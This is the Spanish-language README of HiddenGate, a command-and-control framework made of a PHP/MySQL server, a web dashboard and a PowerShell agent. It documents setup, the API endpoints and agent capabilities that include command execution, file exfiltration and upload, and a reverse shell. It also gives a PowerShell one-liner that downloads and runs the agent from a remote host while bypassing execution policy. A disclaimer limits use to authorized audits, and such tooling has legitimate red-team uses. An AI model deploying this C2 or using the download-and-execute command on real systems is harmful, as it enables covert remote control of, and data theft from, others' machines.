# HiddenGate
Un simple C2 escrito en PHP y Powershell


---

## Arquitectura

```
┌──────────────┐      HTTP      ┌──────────────────┐
│  Agent.ps1   │ ◄────────────► │  api.php         │
│  (PowerShell)│                │  (REST endpoints) │
└──────────────┘                └────────┬─────────┘
                                         │
                               ┌─────────▼─────────┐
                               │    MySQL/MariaDB   │
                               │  c2_server database│
                               └───────────────────┘
                                         ▲
                               ┌─────────┴─────────┐
                               │  dashboard.php     │
                               │  (Panel Web)       │
                               └───────────────────┘
```

---

## Requisitos

- **Servidor:** Apache + PHP 8+ con extensión `mysqli`
- **Base de datos:** MySQL o MariaDB
- **Cliente:** PowerShell 5.1+ (Windows)

---

## Instalación

### 1. Base de datos

Las tablas se crean automáticamente al primer acceso. Solo asegúrate de que MySQL/MariaDB esté corriendo:

```bash
# Iniciar MySQL/MariaDB (XAMPP)
C:\xampp\mysql\bin\mysqld.exe
```

### 2. Configuración

Edita `config.php` con tus credenciales MySQL:

```php
$DB_HOST = '127.0.0.1';
$DB_PORT = 3306;
$DB_USER = 'root';
$DB_PASS = '';
$DB_NAME = 'c2_server';

define('C2_PASS', 'Y0urC2P@ss!');   // Token para el panel web
```

### 3. Desplegar

Copia todos los archivos en el webroot (ej: `C:\xampp\htdocs\comando\`).

### 4. Acceder al panel

```
http://localhost/comando/dashboard.php
```

El token de autenticación está visible en la barra superior (cámbialo en `config.php`).

---

## Agente PowerShell

### Ejecución simple

```powershell
powershell -ExecutionPolicy Bypass -File agent.ps1
```

### One-liner (descarga remota)

```powershell
powershell -NoP -Ep Bypass -c "iex((New-Object Net.WebClient).DownloadString('http://TU-IP/comando/agent.ps1'))"
```

### Parámetros

| Parámetro | Default | Descripción |
|-----------|---------|-------------|
| `ServerUrl` | `http://127.0.0.1/comando/api.php` | URL del C2 |
| `Interval` | `5` | Segundos entre check-ins |

```powershell
.\agent.ps1 -ServerUrl "http://192.168.1.100/comando/api.php" -Interval 3
```

---

## Endpoints API

| Action | Uso | Descripción |
|--------|-----|-------------|
| `ping` | `?action=ping` | Health check |
| `register` | `?action=register&name=X&host=X&user=X&ip=X&os=X` | Registrar agente |
| `checkin` | `?action=checkin&name=X` | Heartbeat del agente |
| `gettask` | `?action=gettask&name=X` | Obtener comando pendiente |
| `sendresult` | `?action=sendresult&mid=X&result=X` | Enviar resultado |
| `send_cmd` | `?action=send_cmd&auth=TOKEN&agent_id=X&cmd=X&type=X` | Encolar comando |
| `list_agents` | `?action=list_agents&auth=TOKEN` | Listar agentes |
| `get_agent_cmds` | `?action=get_agent_cmds&auth=TOKEN&id=X` | Historial del agente |
| `store_file` | `?action=store_file&name=X&file=X&data=BASE64` | Almacenar archivo |
| `list_files` | `?action=list_files&auth=TOKEN&id=X` | Archivos descargados |

---

## Funcionalidades del Agente

| Tipo | Formato | Descripción |
|------|---------|-------------|
| `cmd` | `whoami` | Ejecuta comando CMD |
| `dir` | `dir` (o `dir;C:\ruta`) | Lista directorio |
| `upload` | `upload;C:\ruta\dest.exe;BASE64` | Recibe archivo del panel |
| `download` | `download;C:\ruta\archivo` | Envía archivo al servidor |
| `revshell` | `revshell;IP;PUERTO` | Reverse shell (job separado, no bloquea) |

---

## Panel Web

El dashboard cuenta con:

- **Tabla de agentes** con ID, nombre, IP, estado (online/offline), última conexión
- **Pestañas:** Comandos, Reverse Shell, Subir archivo, Archivos remotos
- **Registros** en vivo con todas las interacciones
- **Historial** completo de comandos del agente seleccionado
- **Auto-actualización** cada 10 segundos
- **Detección de conexión** — agente marcado offline si no hace checkin en >30s

### Captura

![C2 Dashboard](https://i.imgur.com/placeholder.png)

---

## Seguridad

> **Disclaimer:** Esta herramienta es únicamente para auditorías de seguridad autorizadas y entornos controlados. El uso no autorizado puede violar leyes locales e internacionales.

- Cambia `C2_PASS` en `config.php` por una contraseña segura
- El panel web usa el token vía query string (considera HTTPS en producción)
- Los agentes se identifican por nombre (sin autenticación adicional)
- Los archivos subidos se almacenan en `uploads/`

---

## Personalización

### Estilo

El dashboard usa CSS personalizado con variables de color en `:root`. Cambia los colores base editando el bloque `:root` en `dashboard.php`.

### Intervalos

- Check-in del agente: parámetro `-Interval` (default 5s)
- Refresco del panel: `setInterval(loadAgents, 10000)` (10s)
- Timeout offline: `INTERVAL 30 SECOND` en `api.php`

---

## Licencia

MIT
